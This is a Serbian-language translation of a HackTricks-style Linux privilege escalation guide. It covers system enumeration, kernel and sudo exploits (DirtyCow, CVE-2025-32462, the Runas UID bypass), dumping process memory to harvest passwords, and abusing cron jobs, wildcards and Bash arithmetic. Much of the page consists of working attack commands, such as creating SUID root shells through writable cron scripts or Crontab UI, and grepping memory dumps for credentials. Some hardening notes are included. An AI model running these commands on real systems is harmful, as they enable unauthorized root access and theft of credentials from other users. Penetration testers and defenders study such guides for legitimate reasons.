# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Podizanje privilegija u Linuxu

{{#include ../../../banners/hacktricks-training.md}}

Za širi kontekst i istorijske metode enumeracije, uporedite g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation i linux-private-i resurse navedene u referencama.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Informacije o sistemu

### <span class="translation-source-anchor" id="os-info"></span>Informacije o OS-u

Počnimo sa prikupljanjem informacija o operativnom sistemu koji je pokrenut

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Putanja

Ako **imate dozvole za pisanje u bilo kojoj fascikli unutar promenljive `PATH`** , možda ćete moći da preuzmete kontrolu nad nekim bibliotekama ili binarnim datotekama:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Informacije o okruženju

Ima li zanimljivih informacija, lozinki ili API ključeva u promenljivama okruženja?

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>Eksploiti za kernel

Proverite verziju kernela i da li postoji neki eksploит koji može da se iskoristi za podizanje privilegija

Odeljak [Kernel/LPE/CVE](../../main-system-information/kernel-lpe-cves/README.md) sadrži slučajeve lokalnog podizanja privilegija i veze ka detaljnijim tekstovima o Linux kernelu u oblasti Binary Exploitation. Pre testiranja nekog primera, proverite da li su verzija i konfiguracija sistema ranjive.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

Dobar spisak ranjivih verzija kernela i neke već **kompajlirane eksploite** možete pronaći ovde: [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) i [eksploiti sa Exploit-DB-a](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
Ostali sajtovi na kojima možete pronaći **kompajlirane eksploite**: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

Da biste sa tog sajta izdvojili sve ranjive verzije kernela, možete da uradite sledeće:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Alati koji mogu da pomognu u potrazi za eksploитима za kernel:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (pokrenite NA žrtvi; proverava eksploite samo za kernel 2.x)

Uvek **pretražite Google po verziji kernela**; možda je vaša verzija kernela navedena u nekom eksploitu, pa ćete tako biti sigurni da je taj eksploит primenljiv.

Dodatne tehnike za eksploataciju kernela:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Podizanje privilegija u Linuxu – Linux kernel <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Verzija sudo-a

Na osnovu ranjivih verzija sudo-a koje se pojavljuju u:

```bash
searchsploit sudo
```

Možete proveriti da li je sudo verzija ranjiva pomoću ovog grep-a.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

Upstream sudo **1.9.14 do 1.9.17** omogućava neprivilegovanim lokalnim korisnicima da eskaliraju privilegije do root-a pomoću opcije `--chroot` kada sudo učitava `/etc/nsswitch.conf` iz direktorijuma pod kontrolom korisnika; upstream je ovo ispravio u verziji **1.9.17p1**. Proverite svaki izvršni sudo binarni fajl sa root setuid-om na relevantnim putanjama, jer `sudo -V` prikazuje samo binarni fajl izabran pomoću `PATH`. Distributivni paketi mogu da prenesu ispravku u starije verzije, a da ne promene upstream niz verzije, pa proverite i status paketa kod dobavljača. Pogledajte [saopštenje održavaoca sudo-a](https://www.openwall.com/lists/oss-security/2025/06/30/3).<sup>[[28]](#references)[[29]](#references)</sup>

Evo [PoC-a](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot) za iskorišćavanje te [ranjivosti](https://nvd.nist.gov/vuln/detail/CVE-2025-32463). Pre pokretanja eksploita proverite da li je vaša verzija `sudo` ranjiva i da li podržava funkciju `chroot`.  

Za više informacija pogledajte izvorno [saopštenje o ranjivosti](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/).<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Zaobilaženje sudo pravila zasnovanih na hostu (CVE-2025-32462)

Upstream sudo **1.8.8 do 1.9.17** može da procenjuje sudoers pravila zasnovana na hostu koristeći **ime hosta koje je uneo korisnik** iz `sudo -h <host>` umesto **stvarnog imena hosta**; upstream je ovo ispravio u verziji **1.9.17p1**. Korisnik i dalje mora da ima odgovarajući sudoers unos na izabranom hostu. Proverite i ispravke koje je preneo dobavljač i alternativne sudo binarne fajlove, kao i lokalnu politiku. Pogledajte [saopštenje održavaoca sudo-a](https://www.openwall.com/lists/oss-security/2025/06/30/2).<sup>[[29]](#references)</sup>

Requirements:
- Ranjiva sudo verzija
- Sudoers pravila specifična za host (host nije ni trenutno ime hosta ni `ALL`)

Primer sudoers obrasca:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

Iskoristite ranjivost lažiranjem dozvoljenog hosta:

```bash
sudo -h devbox id
sudo -h devbox -i
```

Ako se razrešavanje izabranog imena blokira, proverite kako se to ime razrešava na hostu. Sama činjenica da se ime pojavljuje u evidenciji ili konfiguracionoj datoteci ne znači da može da se razreši, a za izmenu datoteke `/etc/hosts` obično su potrebne privilegije za upis.

#### sudo < v1.8.28

Ovo [zaobilaženje Runas UID-a u upstream verziji](https://ubuntu.com/security/CVE-2019-14287) zahteva efektivno sudo pravilo koje dozvoljava izvršavanje komande kao korisnik `ALL`, uz izuzetak za root, kao što je `(ALL, !root) /bin/bash`. Pozivalac takođe mora da ima dozvolu za korišćenje tog pravila, uključujući i sve zahteve za autentifikaciju. Proverite saopštenje za instalirani paket: dobavljači su preneli ispravku u izdanja čija je prikazana upstream verzija i dalje niža od 1.8.28. Samo pravilo `!root` ili stara verzija ne potvrđuju izloženost. Nemojte testirati privilegovanu komandu tokom pasivnog ispitivanja.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Provera potpisa dmesg-a nije uspela

Pogledajte **HTB kutiju smasher2** za **primer** kako bi ova ranjivost mogla da se iskoristi

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>Dodatno popisivanje sistema

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Popišite moguće mere zaštite

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SELinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Izlazak iz kontejnera

Ako se nalazite unutar kontejnera, počnite od sledećeg odeljka o bezbednosti kontejnera, a zatim pređite na stranice o zloupotrebama specifičnim za okruženje za izvršavanje:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Diskovi

Proverite **šta je montirano, a šta demontirano**, gde i zašto. Ako nešto nije montirano, možete pokušati da ga montirate i potražite privatne podatke

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Korisni softver

Popišite korisne izvršne datoteke

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Takođe proverite da li je **instaliran neki kompajler**. To je korisno ako treba da upotrebite neki eksploat za jezgro, jer se preporučuje da ga kompajlirate na mašini na kojoj ćete ga koristiti (ili na sličnoj mašini)

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Instalirani ranjivi softver

Proverite **verzije instaliranih paketa i servisa**. Možda postoji neka stara verzija Nagiosa (na primer) koja bi mogla da se iskoristi za eskalaciju privilegija…\
Preporučuje se da ručno proverite verzije sumnjivijeg instaliranog softvera.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

Ako imate SSH pristup mašini, možete koristiti i **openVAS** da proverite da li je na mašini instaliran zastareo i ranjiv softver.

> [!NOTE] > _Imajte na umu da će ove komande prikazati mnogo informacija koje uglavnom neće biti korisne, zato se preporučuju aplikacije kao što su OpenVAS ili slične, koje će proveriti da li je neka instalirana verzija softvera ranjiva na poznate eksploite_

## <span class="translation-source-anchor" id="processes"></span>Procesi

Pogledajte **koji se procesi** izvršavaju i proverite da li neki proces ima **više privilegija nego što bi trebalo** (možda se tomcat izvršava kao root?)

```bash
ps aux
ps -ef
top -n 1
```

Uvek proverite da li su pokrenuti mogući [**programi za otklanjanje grešaka u electron/cef/chromium-u** ; mogli biste ih zloupotrebiti za eskalaciju privilegija](../../software-information/electron-cef-chromium-debugger-abuse.md). **Linpeas** ih otkriva proverom parametra `--inspect` u komandnoj liniji procesa.\
Такође **проверите своја овлашћења над извршним датотекама процеса**; можда можете да препишете нечију датотеку.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Ланци родитељских и дечјих процеса између корисника

Дечји процес који ради под **другим корисником** од свог родитељског процеса није аутоматски злонамеран, али је користан **сигнал за тријажу**. Неки прелази су очекивани (`root` покреће сервисног корисника, менаџери пријављивања креирају процесе сесије), али необични ланци могу открити омотаче, помоћне алате за отклањање грешака, механизме постојаности или слабе границе поверења у окружењу за извршавање.

Брзи преглед:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

Ако наиђете на неочекивани ланац, прегледајте командну линију родитељског процеса и све датотеке које утичу на његово понашање (`config`, `EnvironmentFile`, помоћне скрипте, радни директоријум, аргументе у које може да се уписује). У неколико стварних случајева ескалације привилегија, у саму дечју датотеку није могло да се уписује, али је то било могуће у **конфигурациону датотеку којом управља родитељски процес** или у ланац помоћних алата.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Обрисани извршни фајлови и отворене обрисане датотеке

Артефактима извршавања често се и даље може приступити **након брисања**. То је корисно и за ескалацију привилегија и за повраћај доказа из процеса који већ има отворене осетљиве датотеке.

Потражите обрисане извршне фајлове:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

Ако `/proc/<PID>/exe` упућује на `(deleted)`, процес и даље извршава стару слику бинарне датотеке из меморије. То је снажан разлог за истрагу јер:

- уклоњена извршна датотека може да садржи занимљиве ниске или акредитиве
- покренути процес можда и даље излаже корисне дескрипторе датотека
- обрисана привилегована бинарна датотека може указивати на недавно неовлашћено мењање или покушај уклањања трагова

Прикупите глобално податке о отвореним обрисаним датотекама:

```bash
lsof +L1
```

Ако пронађете занимљив дескриптор, опоравите датотеку непосредно:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

Ово је нарочито корисно када процес и даље има отворену обрисану тајну, скрипту, извоз базе података или датотеку са заставицом.

### <span class="translation-source-anchor" id="process-monitoring"></span>Праћење процеса

Можете да користите алате као што је [**pspy**](https://github.com/DominicBreuker/pspy) за праћење процеса. То може бити веома корисно за препознавање рањивих процеса који се често извршавају или се покрећу када се испуни одређени скуп услова.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>Linux ProcMon под sudo-ом

[ProcMon за Linux](https://github.com/microsoft/ProcMon-for-Linux) може да прати изабране процесе и системске позиве и да сачува SQLite траг. Ако `sudo -l` дозвољава неограничено извршавање команде `procmon` са root привилегијама, размислите о томе да ли би она могла да надгледа улаз или излаз процеса другог корисника. Ова дозвола је само полазна тачка за проверу: важни су подршка за праћење, делотворна политика и активност одговарајућег процеса. Датотеке трага могу да садрже тајне, зато пажљиво прегледајте одобрене извозе и избегавајте прикупљање података о неповезаним процесима.

### <span class="translation-source-anchor" id="process-memory"></span>Меморија процеса

Неке услуге сервера чувају **акредитиве у читљивом облику у меморији**.\
Обично су вам потребне **root привилегије** да бисте читали меморију процеса који припадају другим корисницима, па је ово обично корисније када већ имате root приступ и желите да откријете још акредитива.\
Међутим, имајте на уму да **као обичан корисник можете читати меморију процеса који су ваши**.

> [!WARNING]
> Имајте на уму да данас већина машина **подразумевано не дозвољава ptrace** , што значи да не можете да направите испис других процеса који припадају вашем непривилегованом кориснику.
>
> Датотека _**/proc/sys/kernel/yama/ptrace_scope**_ контролише доступност ptrace-а:
>
> - **kernel.yama.ptrace_scope = 0**: сви процеси могу да се отклањају грешке, под условом да имају исти UID. Овако је ptrace традиционално функционисао.
> - **kernel.yama.ptrace_scope = 1**: може да се отклања грешка само у надређеном процесу.
> - **kernel.yama.ptrace_scope = 2**: само администратор може да користи ptrace, јер је за то потребна могућност CAP_SYS_PTRACE.
> - **kernel.yama.ptrace_scope = 3**: Ниједан процес не може да се прати помоћу ptrace-а. Када се ова вредност подеси, потребно је поново покренути систем да би се ptrace поново омогућио.

Процес са истим UID-ом који накратко откључа трезор лозинки може представљати засебну границу акредитива. Када је праћење дозвољено, активан процес чији се садржај може исписати може открити лозинку трезора путем својих улазних системских позива или меморије, иако сама шифрована датотека трезора остаје заштићена. `ptrace_scope=0` је само један од предуслова: важни су и подударни акредитиви, могућност исписа циљног процеса, други Linux безбедносни модули и трајање процеса. Да би унос из трезора могао да се користи за Unix root пријављивање, неопходна је посебна провера поновне употребе акредитива. Рутинско пописивање треба да пријави смернице и потенцијалне путање до процеса или трезора, а не да снима улаз или исписује тајне. Погледајте [Yama документацију за kernel](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) и [провере ptrace приступа](https://man7.org/linux/man-pages/man2/ptrace.2.html).

#### GDB

Ако имате приступ меморији FTP услуге (на пример), могли бисте да пронађете хип и претражите акредитиве у њему.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>GDB скрипта

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps и /proc/$pid/mem

За дати ID процеса, **maps приказује како је меморија мапирана у виртуелном адресном простору тог процеса** ; приказује и **дозволе за сваки мапирани регион**. Псеудодатотека **mem** **излаже саму меморију процеса**. Из датотеке **maps** сазнајемо који су **меморијски региони читљиви** и који су њихови помаци. Ове информације користимо да бисмо **поставили позицију у датотеци mem и исписали све читљиве регионе** у датотеку.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` омогућава приступ **физичкој** меморији система, а не виртуелној меморији. Виртуалном адресном простору кернела може се приступити помоћу /dev/kmem.\
Обично, `/dev/mem` могу да читају само **root** и чланови групе **kmem** .

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>ProcDump за Linux

ProcDump је Linux реимагинација класичног алата ProcDump из скупа алата Sysinternals за Windows. Преузмите га овде: [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Алати

За испис меморије процеса можете користити:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_Можете ручно уклонити захтев за root привилегијама и исписати процес чији сте власник
- Скрипта A.5 са [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) (потребан је root)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>Акредитиви из меморије процеса

#### <span class="translation-source-anchor" id="manual-example"></span>Ручни пример

Ако утврдите да је процес за аутентификацију покренут:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

Можете исписати процес (погледајте претходне одељке за различите начине исписа меморије процеса) и потражити акредитиве у меморији:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

Алат [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) ће **украсти акредитиве у чистом тексту из меморије** и из неких **познатих датотека**. За исправан рад су му потребне root привилегије.

| Функција                                           | Назив процеса         |
| ------------------------------------------------- | -------------------- |
| GDM лозинка (Kali Desktop, Debian Desktop)       | gdm-password         |
| GNOME привезак за кључеве (Ubuntu радна површина, Arch Linux радна површина) | gnome-keyring-daemon |
| LightDM (Ubuntu radna površina)                          | lightdm              |
| VSFTPd (активне FTP везе)                   | vsftpd               |
| Apache2 (aktivne HTTP Basic Auth sesije)         | apache2              |
| OpenSSH (aktivne SSH sesije – upotreba sudo-a)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>Regex izrazi za pretragu/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>Zakazani/Cron poslovi

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Crontab UI (alseambusher) pokrenut kao root – eskalacija privilegija putem veb-planera

Ako veb-panel „Crontab UI” (alseambusher/crontab-ui) radi kao root i vezan je samo za loopback, i dalje mu možete pristupiti prosleđivanjem lokalnog porta putem SSH-a i kreirati privilegovani posao radi eskalacije.<sup>[[1]](#references)[[4]](#references)</sup>

Uobičajeni niz koraka
- Otkrijte port dostupan samo na loopback interfejsu (npr. 127.0.0.1:8000) i Basic-Auth oblast koristeći `ss -ntlp` / `curl -v localhost:8000`
- Pronađite akreditive u operativnim artefaktima:
  - Rezervne kopije/skripte sa `zip -P <password>`
  - systemd jedinica koja otkriva `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."`
- Napravite tunel i prijavite se:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Napravite posao sa visokim privilegijama i odmah ga pokrenite (kreira SUID ljusku):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Koristite je:
```bash
/tmp/rootshell -p   # root shell
```

Ojačavanje bezbednosti
- Nemojte pokretati Crontab UI kao root; ograničite ga namenskim korisnikom i minimalnim dozvolama
- Vežite ga za localhost i dodatno ograničite pristup zaštitnim zidom/VPN-om; nemojte ponovo koristiti lozinke
- Izbegavajte ugrađivanje tajni u datoteke jedinica; koristite skladišta tajni ili EnvironmentFile dostupnu samo root-u
- Omogućite nadzor i beleženje izvršavanja poslova na zahtev

Proverite da li je neki zakazani posao ranjiv. Možda možete da iskoristite skriptu koju izvršava root (ranjivost sa džoker znakom? možete li da izmenite datoteke koje root koristi? da koristite simboličke veze? da napravite određene datoteke u direktorijumu koji root koristi?).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

Ako se koristi `run-parts`, proverite koja imena će se zaista izvršavati:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

Time se izbegavaju lažno pozitivni rezultati. Direktorijum za periodične zadatke sa dozvolom za upis koristan je samo ako se ime vaše datoteke sa korisnim sadržajem poklapa sa lokalnim pravilima za `run-parts`.

### <span class="translation-source-anchor" id="cron-path"></span>Cron putanja

На пример, унутар _/etc/crontab_ можете пронаћи PATH: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_Обратите пажњу на то да корисник „user“ има дозволу за писање у /home/user_)

Ако root корисник унутар ове crontab датотеке покуша да изврши неку команду или скрипту без подешавања путање. На пример: _\* \* \* \* root overwrite.sh_\
Тада можете добити root љуску помоћу:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron који користи скрипту са џокер-знаком (инјекција џокер-знака)

Ako skriptu izvršava root, a ona unutar komande sadrži „\*“, ovo bi moglo da se iskoristi za izazivanje nepredviđenih posledica (kao što je eskalacija privilegija). Primer:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**Ako ispred džoker znaka stoji putanja kao što je** _**/some/path/\***_ **, nije ranjiva (čak ni** _./\*_ **nije).**

На следећој страници погледајте још трикова за искоришћавање џокер-знакова:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Инјекција у Bash аритметичко проширење у парсерима cron евиденција

Bash аритметика може да протумачи непоуздан текст као израз. У погођеним Bash контекстима, индекс низа унутар тог израза може да изврши замену команде. Ако привилеговани cron/парсер у такво аритметичко поређење постави текст евиденције под контролом нападача, замена може да се изврши под идентитетом парсера.<sup>[[22]](#references)</sup> То зависи од тачног Bash израза и верзије; самостални низ `$(...)0` у проширеној променљивој сам по себи није поуздан доказ поновне евалуације.

Улаз такође може потицати из метаподатака датотеке или другог поља прочитаног са локације у коју корисник може да уписује. На пример, привилегована скрипта за чишћење која чита ознаку `Producer` слике и пореди је са `[[ "$producer" -eq "expected" ]]` врши аритметичко поређење, иако је променљива под наводницима. Пратите идентитет под којим се задатак извршава, датотеке које могу да обезбеде ознаку, све трансформације пре поређења и тачно понашање Bash-а. За текстуалне ознаке користите поређење стрингова; за бројеве проверите да се улаз састоји од децималних цифара пре аритметичких операција. Погледајте [правила Bash аритметике](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html).

- Типичан рањиви образац:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- Безбедна локална провера понашања механизма индекса низа (без привилегованог процеса или измене датотеке):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

Пратите стварну заказану скрипту и дословну путању улаза коју она отвара. Чак и када у саму датотеку евиденције не може да се уписује, корисник који може да пише у њену родитељску фасциклу без sticky бита и да јој приступа можда може да замени њену ставку у директоријуму; `namei -l` помаже да се разликују те дозволе. Другачија путања евиденције у коју може да се уписује, недоступан распоређивач или парсер који то поље никада не обрађује као Bash аритметику не доказују постојање овог пута.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Преписивање cron скрипте и симболички линк

Ako možete **da izmenite cron skriptu** koju izvršava root, veoma lako možete dobiti shell:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

Ako skripta koju izvršava root koristi **direktorijum kojem imate pun pristup**, možda bi bilo korisno da obrišete tu fasciklu i **napravite simboličku vezu ka drugoj fascikli** koja sadrži skriptu pod vašom kontrolom

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Provera simboličkih veza i bezbednije rukovanje datotekama

Pri proveri privilegovanih skripti/binarnih datoteka koje čitaju ili upisuju datoteke preko putanje, proverite kako se obrađuju veze:

- `stat()` prati simboličku vezu i vraća metapodatke cilja.
- `lstat()` vraća metapodatke same veze.
- `readlink -f` i `namei -l` pomažu da se utvrdi krajnji cilj i prikažu dozvole svake komponente putanje.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Za odbranu/razvoj, bezbedniji obrasci za zaštitu od trikova sa simboličkim vezama obuhvataju:

- `O_EXCL` sa `O_CREAT`: ne uspeva ako putanja već postoji (sprečava napadače da unapred naprave veze/datoteke).
- `openat()`: rad u odnosu na pouzdani deskriptor datoteke direktorijuma.
- `mkstemp()`: atomsko kreiranje privremenih datoteka sa bezbednim dozvolama.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Cron binarne datoteke sa prilagođenim potpisom i upisivim sadržajem
Običan korisnik koji može da upisuje u tačnu binarnu datoteku koju pokreće root cron posao može da pređe granicu privilegija, ali provera prilagođenog potpisa može da odbije zamenu bez potpisa. U dokumentovanom slučaju, ELF datoteka u vlasništvu root-a imala je režim `0760`, koji je članu njene grupe omogućavao upis, dok je root vlasnik mogao da je izvršava. Vidljiv trag procesa pokazao je da `objcopy` izdvaja `.text_sig` pre nego što posao pokrene binarnu datoteku; cela skripta za proveru nije bila čitljiva.<sup>[[2]](#references)</sup>

